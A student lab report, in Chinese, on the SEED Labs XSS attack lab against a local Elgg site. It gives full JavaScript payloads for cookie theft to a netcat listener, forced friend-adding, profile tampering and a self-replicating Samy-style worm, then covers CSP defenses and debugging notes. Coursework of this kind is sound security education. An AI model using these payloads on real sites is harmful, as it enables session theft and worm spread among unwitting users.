课程实践报告
| 课 程 |     | 网络攻防技术(314006040) |     |
| --- | --- | ----------------- | --- |
课序号
2
| 作业名称 |     | XSS 攻击实验 |               |
| ---- | --- | -------- | ------------- |
| 评 分  |     |          |               |
| 姓 名  | （已隐去） | 学号       | （已隐去） |
评阅意见

网络攻防技术(314006040)
1 作业题目
| 利用这些漏洞发动攻击，就像 |                            | SamyKamkar        | 在 2005 年通过臭名 |
| ------------- | -------------------------- | ----------------- | ------------ |
| 昭著的 Samy      | 蠕虫对 MySpace                | 所做的那样。此攻击的最终目标是在用 |              |
| 户之间传播         | XSS 蠕虫，这样无论谁查看受感染的用户配置文件都会 |                   |              |
受到感染，无论谁受感染都会将您（即攻击者）添加到他/她的好友
列表中
2 实验环境与测试端口构造方法
实验环境
SEEDUbuntu20.04VM
实验步骤
一、实验准备
| 1. 改/etc/hosts（VM终端），可以发现虚拟机内已有 |     |     |     |
| ------------------------------- | --- | --- | --- |

网络攻防技术(314006040)
2. 配镜像打开dockerhub
3. 在labsetup目录中执行
dcbuild
dcup
dockps
看到elgg-10.9.0.5和mysql-10.9.0.6两个容器

网络攻防技术(314006040)
| 4. VM 里 Firefox打开 | http://www.seed-server.com，能看到 |     |     | Elgg 页面， |
| ----------------- | ------------------------------ | --- | --- | -------- |
并用alice/seedalice账号登录测试。
二、任务一：弹窗
1.登录samy（samy/seedsamy），点右上角头像→EditProfile。
| 2. 在 Briefdescription | （ 简 短 | 描 述 ） | 字 段 | 直 接 输 入 |
| --------------------- | ----- | ----- | --- | ------- |
<script>alert('XSS');</script>

网络攻防技术(314006040)
三、任务二：弹出
cookie
<img src=http://10.9.0.1:5555...>
四、任务三：把 偷回攻击者
cookie
在vm终端执行nc-lknv5555开监听
在samy 的briefdescription 里植入<script>alert(document.cookie);</script>

网络攻防技术(314006040)
监听收到
五、任务四：让访问者自动加 好友
samy
1. 摸清真实请求。用alice登录，开着F12Network，手动在samy 资料页点
"AddFriend"，找到：
2. 写攻击代码：编辑samy 的Aboutme字段
点击edithtml并输入
<scripttype="text/javascript">
window.onload=function(){
varAjax=null;
varts="&__elgg_ts="+elgg.security.token.__elgg_ts;
vartoken="&__elgg_token="+elgg.security.token.__elgg_token;
varsamyGuid=59;//已从elgg.sql确认samy的guid是59
varsendurl="http://www.seed-server.com/action/friends/add?friend="
+samyGuid+ts+token;
Ajax=newXMLHttpRequest();
Ajax.open("GET",sendurl,true);

网络攻防技术(314006040)
Ajax.send();
}
</script>
3. 验证：
六、任务五：篡改访问者的资料
1.将samy的aboutme 修改为
<scripttype="text/javascript">
window.onload=function(){

网络攻防技术(314006040)
varuserName="&name="+elgg.session.user.name;
varguid="&guid="+elgg.session.user.guid;
varts="&__elgg_ts="+elgg.security.token.__elgg_ts;
vartoken="&__elgg_token="+elgg.security.token.__elgg_token;
varcontent=userName+guid+ts+token
+"&description="+encodeURIComponent("Samyismyhero!");
varsamyGuid=59;
varsendurl="http://www.seed-server.com/action/profile/edit";
if(elgg.session.user.guid!=samyGuid)//←行①
{
varAjax=null;
Ajax=newXMLHttpRequest();
Ajax.open("POST",sendurl,true);
Ajax.setRequestHeader("Content-Type",
"application/x-www-form-urlencoded");
Ajax.send(content);
}
}
</script>
2. 查看结果
Alice 账户访问samy资料页后自己资料页变为samyismyhero

网络攻防技术(314006040)
七、任务六：自我传播的 蠕虫
XSS
1. 把蠕虫代码本身作为description 写进受害者资料
替换为
<scriptid="worm">
window.onload=function(){
varheaderTag="<scriptid=\"worm\"type=\"text/javascript\">";
varjsCode=document.getElementById("worm").innerHTML;
vartailTag="</"+"script>";
varwormCode=encodeURIComponent(headerTag+jsCode+tailTag);
varuserName="&name="+elgg.session.user.name;
varguid="&guid="+elgg.session.user.guid;
varts="&__elgg_ts="+elgg.security.token.__elgg_ts;
vartoken="&__elgg_token="+elgg.security.token.__elgg_token;
varcontent=userName+guid+ts+token+"&description="+wormCode;
varsamyGuid=59;
varsendurl="http://www.seed-server.com/action/profile/edit";
if(elgg.session.user.guid!=samyGuid){
varAjax=newXMLHttpRequest();
Ajax.open("POST",sendurl,true);
Ajax.setRequestHeader("Content-Type",
"application/x-www-form-urlencoded");
Ajax.send(content);
varAjax2=newXMLHttpRequest();
Ajax2.open("GET",
"http://www.seed-server.com/action/friends/add?friend="
+samyGuid+ts+token,true);
Ajax2.send();

网络攻防技术(314006040)
}
}
</script>
2.结果如下
Alice：

网络攻防技术(314006040)
Bob：

网络攻防技术(314006040)
| 八、任务七：用 | 防御  |     |     |
| ------- | --- | --- | --- |
CSP XSS
1. 访问三个网址
不同CSP配置下脚本加载测试结果表
| 测试区块 | 32a（无CSP） | 32b | 32c |
| ---- | --------- | --- | --- |
Failed（策略没列nonce，
| area1(nonce111) | OK  |     | OK  |
| --------------- | --- | --- | --- |
内联一律禁）
| area2(nonce222)  | OK  | Failed        | Failed |
| ---------------- | --- | ------------- | ------ |
| area3(无nonce内联)  | OK  | Failed        | Failed |
| area4(self)      | OK  | OK            | OK     |
| area5(example60) | OK  | Failed（不在白名单） | Failed |
| area6(example70) | OK  | OK            | OK     |
无反应（内联事件处理器
| 按钮onclick | 弹窗  |     | -   |
| --------- | --- | --- | --- |
属内联脚本，被禁）

网络攻防技术(314006040)

网络攻防技术(314006040)
2. 改32b，救活area5 和6
进入docker 修改32b

网络攻防技术(314006040)
3. 改32c的PHP，救活area1、2、4、5、6
Nano/var/www/csp/phpindex.php
area3 没有nonce，要救它只能加'unsafe-inline'，那会同时放行所有内联
脚本、令CSP形同虚设，所以正确答案就是让它保持Failed
4. 任务5：解释CSP 为什么能防XSS
XSS的原理是HTML分不清代码和数据，因此注入的<script>和网站自己
的代码无法区分开，但CSP 规定内联代码必须持有服务器本次响应新生
成的nonce，使得攻击者塞入的<script>无法拿到该变化值，因此无法执
行，强制将代码和数据分离；且外链代码必须来自域名白名单，攻击者

网络攻防技术(314006040)
控制的站点进不了白名单；即使过滤失误，防御点从服务器过滤输入前
移到浏览器控制执行也使得最后一步执行会被掐断。
问题部分
| （一）Question1（行①②为什么需要）：__elgg_ts和__elgg_token |                    |                   |        |               | 是Elgg 的 |
| --------------------------------------------- | ------------------ | ----------------- | ------ | ------------- | ------- |
| anti-CSRF                                     | 时间戳+令牌，服务器要求每个     |                   | action | 请求都带上这对当次会话有效 |         |
| 的参数，否则一律拒绝。JS里elgg.security.token             |                    |                   |        | 是页面内嵌的全局对象，同源 |         |
| 脚本可以直接读到——这正是                                 |                    | XSS能绕过CSRF        |        | 防御的关键：CSRF    | 防的是“别的  |
| 网站替你发请求”，而XSS                                 | 代码就跑在同一个站里，令牌唾手可得。 |                   |        |               |         |
| （二）Question2（只有Editor                         |                    | 模式还能攻击吗）：能。Editor |        |               | 模式只是给内  |
容额外包一些无害的HTML标签（如<p>），并不会删改或转义<script>本身，
代码存下来后浏览器仍会执行，攻击照样成功。
（三）Question3（行①的作用）：防止samy自我感染。删掉这行再访问会
| 观察到：samy | 自己看自己主页时，自己的资料也被改写——蠕虫会把作者本人 |     |     |     |     |
| -------- | ---------------------------- | --- | --- | --- | --- |
当成受害者。如果描述里是蠕虫代码，还可能反复覆盖、破坏原始毒源，所以真
| 正的Samy | 蠕虫都带这个判断。 |     |     |     |     |
| ------ | --------- | --- | --- | --- | --- |
3 实验总结
有趣观察与感受
| 我本次实验遇到了很多次问题，首先是一开始根本无法打开 |                |                      |                     |     | elgg 网站，打 |
| -------------------------- | -------------- | -------------------- | ------------------- | --- | --------- |
| 开的仍然是上次                    | seedlabs。我通过告诉 |                      | ai 这个情况后才知道这是因为这个容器 |     |           |
| 是上次实验已经占用的，新的elgg          |                | 容器可能因为ip被占用或是根本没启动。通 |                     |     |           |
过清理旧容器，拉取镜像配置加速后重新构建启动，才成功打开elgg网站。
第二次问题出现在实验中途。由于实验没有连贯完成，我在从教室回到寝室
| 之后再继续做实验发现网站打不开了，先前的配置以及pingbaidu |     |     |     |              | 全部正常，不 |
| --------------------------------- | --- | --- | --- | ------------ | ------ |
| 知道问题出现在哪里。我一步一步排除原因，dockps        |     |     |     | 测出容器在跑，域名也解析 |        |

网络攻防技术(314006040)
| 正确，但是ping-c2www.seed-server.com | 得到： |     |
| ------------------------------- | --- | --- |
PINGwww.seed-server.com(10.9.0.5)56(84)bytesofdata.
---www.seed-server.compingstatistics---
2packetstransmitted,0received,100%packetloss,time1036ms
| 且curl-Ihttp://www.seed-server.com | 失败，通过ai | 我了解到这是典型的VM |
| --------------------------------- | ------- | ----------- |
重启后Docker 虚拟网络状态损坏：容器还活着，但宿主机到容器网段的桥接/路
| 由没有正确恢复。但是重启 docker 重建桥和路由之后已经提示正常却还是打不 |     |     |
| --------------------------------------- | --- | --- |
开
| 排除了服务器端的问题，只剩下 Firefox | 自身设置问题了。后来发现是https |     |
| ---------------------- | ------------------ | --- |
被自动升级成了https了。整个配置里没有<VirtualHost*:443>，也没装任何SSL
证书，没有https服务，因此网页失效。

网络攻防技术(314006040)
在自动添加好友的任务中，我始终无法收到friend/add 请求，无法自动添加
好友。将代码改为<script>alert('XSS');</script>又可以正常出现弹窗。我原本以
为是script 被<p>包裹的问题，但是ai 说这并不影响。查看console 发现有报错：
UncaughtReferenceError:elggisnotdefined
<anonymous>http://www.seed-server.com/profile/samy:52
<anonymous>http://www.seed-server.com/profile/samy:61
手动请求：
Varx=newXMLHttpRequest();x.open("GET","http://www.seed-server.com/action/friends/add?friend=59
&__elgg_ts="+elgg.security.token.__elgg_ts+"&__elgg_token="+elgg.security.token.__elgg_token,true);x.send()
发现samy出现在好友列表，说明攻击逻辑完全正确，问题100%出在“代码没存进页面/没被执行”

网络攻防技术(314006040)
页面正常且账户为他人账户，ctrl+U查询到script 正常。为了查找问题到底出在
哪，我把代码改成了
<p><scripttype="text/javascript">
window.addEventListener("load",function(){
alert("A:load触发");
varts="&__elgg_ts="+elgg.security.token.__elgg_ts;
vartoken="&__elgg_token="+elgg.security.token.__elgg_token;
alert("B:token="+elgg.security.token.__elgg_ts);
varsamyGuid=59;
varsendurl="http://www.seed-server.com/action/friends/add?friend="+samyGuid+ts+token;
varAjax=newXMLHttpRequest();
Ajax.open("GET",sendurl,true);
Ajax.send();
alert("C:请求已发送");
});
</script></p>
发现只有alive弹窗，其余均没有。

网络攻防技术(314006040)
更是证实load没有发生。
““永远加载不完的资源”是什么？我几乎可以断定：Task3残留在samy的Briefdescription
里的那行<imgsrc=http://10.9.0.1:5555...>！你把nc关掉之后，浏览器每次打开samy的
页面都会尝试加载这张“图片”，连接被无声丢弃、永远等不到响应，load事件就被它卡
死了。”。所以我才发现是由于上一阶段实验注入的内容卡住了页面。
可传递蠕虫实验中，一开始我的代码没包进window.onload，导致它在页面解析到一半
就立刻执行，而那时elgg对象还没加载出来。所以蠕虫在所有访问者的浏览器上都是
刚启动就死，从没发出过POST，alice自然没被感染。后续更新代码后成功。
心得体会
通过本实验，我认识到实验需要严谨。每一步操作都会对下一步操作造成影
响，所以如果是不需要的操作理应清除，否则会影响下一步实验结果，导致一直
不能成功。而且实验过程中应当注意任何细节，比如在自动加好友的实验中，我
其实早就发现页面始终处于加载状态，但是并没有深究为什么会这样，而是一直
在盲目地测试，直到最后被ai 一步步检测出问题。如果我提早提出这个疑点，就
会节省很多时间和token。
Task6里一开始我的console 报错：
UncaughtReferenceError:elggisnotdefinedatprofile/samy:56。
这个错误现场说明——DOM自复制和 window.onload 必须同时满足：蠕虫既要
等 elgg 就绪才能发请求，又要用 getElementById("worm").innerHTML 从页面取
回自身。这两个约束叠加是Task6比前两个任务难的地方，写进报告里正好呼应
手册说的“DOMapproachisrequired,becauseitismorechallenging”。